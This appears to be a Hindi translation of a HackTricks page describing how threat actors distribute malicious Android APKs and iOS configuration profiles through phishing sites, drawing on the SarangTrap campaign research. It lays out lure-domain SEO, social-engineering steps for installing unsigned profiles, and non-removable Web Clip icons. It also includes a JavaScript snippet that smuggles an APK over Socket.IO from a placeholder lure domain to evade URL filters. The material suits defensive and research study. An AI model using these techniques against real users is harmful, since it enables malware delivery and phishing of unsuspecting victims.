# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>मोबाइल फ़िशिंग और दुर्भावनापूर्ण ऐप वितरण (Android और iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> यह पृष्ठ फ़िशिंग (SEO, सोशल इंजीनियरिंग, नकली स्टोर, डेटिंग ऐप्स, आदि) के माध्यम से ख़तरा पैदा करने वाले लोगों द्वारा वितरित किए जाने वाले **दुर्भावनापूर्ण Android APKs** और **iOS मोबाइल-कॉन्फ़िगरेशन प्रोफ़ाइलों** की तकनीकों को कवर करता है, आदि)।
> यह सामग्री Zimperium zLabs द्वारा उजागर किए गए SarangTrap अभियान (2025) और अन्य सार्वजनिक शोध पर आधारित है।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>हमले का क्रम

1. **SEO/फ़िशिंग इन्फ़्रास्ट्रक्चर**
   * मिलते-जुलते दर्जनों डोमेन पंजीकृत करें (डेटिंग, क्लाउड शेयर, कार सेवा…)।  
     – Google में रैंक करने के लिए `<title>` एलिमेंट में स्थानीय भाषा के कीवर्ड और इमोजी इस्तेमाल करें।  
     – एक ही लैंडिंग पेज पर Android (`.apk`) और iOS—*दोनों* के इंस्टॉल करने के निर्देश होस्ट करें।
2. **पहले चरण का डाउनलोड**
   * Android: किसी *अहस्ताक्षरित* या “तृतीय-पक्ष स्टोर” APK का सीधा लिंक।  
   * iOS: `itms-services://` या किसी दुर्भावनापूर्ण **mobileconfig** प्रोफ़ाइल का साधारण HTTPS लिंक (नीचे देखें)।
3. **Android इंस्टॉल के बाद का व्यवहार**
   * C2-नियंत्रित निष्पादन, अनुमतियों का दुरुपयोग, ड्रॉपर बायपास, पृष्ठभूमि में डेटा संग्रह और इंस्टॉल के बाद मैलवेयर के अन्य व्यवहारों की जानकारी नीचे दिए गए समर्पित Android मैलवेयर पोस्ट-एक्सप्लॉइटेशन पेज पर दी गई है।
4. **iOS डिलीवरी तकनीक**
   * एक **मोबाइल-कॉन्फ़िगरेशन प्रोफ़ाइल** डिवाइस को “MDM”-जैसी निगरानी में नामांकित करने के लिए `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` आदि का अनुरोध कर सकती है।  
   * सोशल इंजीनियरिंग के निर्देश:
     1. सेटिंग्ज़ खोलें ➜ *प्रोफ़ाइल डाउनलोड की गई*।
     2. *इंस्टॉल* पर तीन बार टैप करें (फ़िशिंग पेज पर स्क्रीनशॉट दिए गए हैं)।  
     3. अहस्ताक्षरित प्रोफ़ाइल पर भरोसा करें ➜ हमलावर को App Store की समीक्षा के बिना *संपर्क* और *फ़ोटो* की अनुमतियाँ मिल जाती हैं।
5. **iOS Web Clip पेलोड (फ़िशिंग ऐप आइकन)**
   * `com.apple.webClip.managed` पेलोड **फ़िशिंग URL को होम स्क्रीन पर पिन** कर सकते हैं और उसके साथ ब्रांडेड आइकन/लेबल दिखा सकते हैं।
   * Web Clips **पूरी स्क्रीन पर** चल सकते हैं (ब्राउज़र UI छिप जाता है) और उन्हें **हटाया न जा सकने वाला** चिह्नित किया जा सकता है, जिससे आइकन हटाने के लिए पीड़ित को प्रोफ़ाइल हटानी पड़ती है।<sup>[[3]](#references)</sup>
6. **नेटवर्क लेयर**
   * साधारण HTTP, अक्सर पोर्ट 80 पर, HOST हेडर के साथ जैसे `api.<phishingdomain>.com`।
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (TLS नहीं → आसानी से पकड़ा जा सकता है)।

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Android मैलवेयर का पोस्ट-एक्सप्लॉइटेशन

पोस्ट-इंस्टॉलेशन Android मैलवेयर की तकनीकों, जैसे C2, Accessibility का दुरुपयोग, ओवरले, ATS ऑटोमेशन, चरणबद्ध DEX लोडिंग, प्रीमियम SMS और पर्सिस्टेंस के लिए देखें:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Socket.IO/WebSocket-आधारित APK स्मगलिंग + नकली Google Play पेज

हमलावर तेजी से स्थिर APK लिंक की जगह Google Play जैसे दिखने वाले भ्रामक पेजों में एम्बेड किए गए Socket.IO/WebSocket चैनल इस्तेमाल कर रहे हैं। इससे पेलोड URL छिप जाता है, URL/एक्सटेंशन फ़िल्टरों को बायपास किया जा सकता है और इंस्टॉल का अनुभव वास्तविक लगता है।<sup>[[2]](#references)[[4]](#references)</sup>

वास्तविक हमलों में देखा गया सामान्य क्लाइंट फ़्लो:

<details>
<summary>Socket.IO नकली Play डाउनलोडर (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

यह सरल नियंत्रणों से कैसे बच निकलता है:
- कोई स्थिर APK URL दिखाई नहीं देता; WebSocket फ़्रेम से पेलोड को मेमोरी में दोबारा बनाया जाता है।
- सीधे .apk रिस्पॉन्स को रोकने वाले URL/MIME/एक्सटेंशन फ़िल्टर WebSockets/Socket.IO के ज़रिए टनल किए गए बाइनरी डेटा को शायद न पकड़ पाएं।
- जो क्रॉलर और URL सैंडबॉक्स WebSockets नहीं चलाते, वे पेलोड प्राप्त नहीं कर पाएंगे।

WebSocket तकनीकों और टूलिंग के बारे में यह भी देखें:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [रोमांस का काला पक्ष: SarangTrap जबरन वसूली अभियान](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Apple डिवाइसों के लिए Web Clips पेलोड सेटिंग](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [इंडोनेशियाई और वियतनामी Android उपयोगकर्ताओं को निशाना बनाने वाला बैंकर ट्रोजन](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
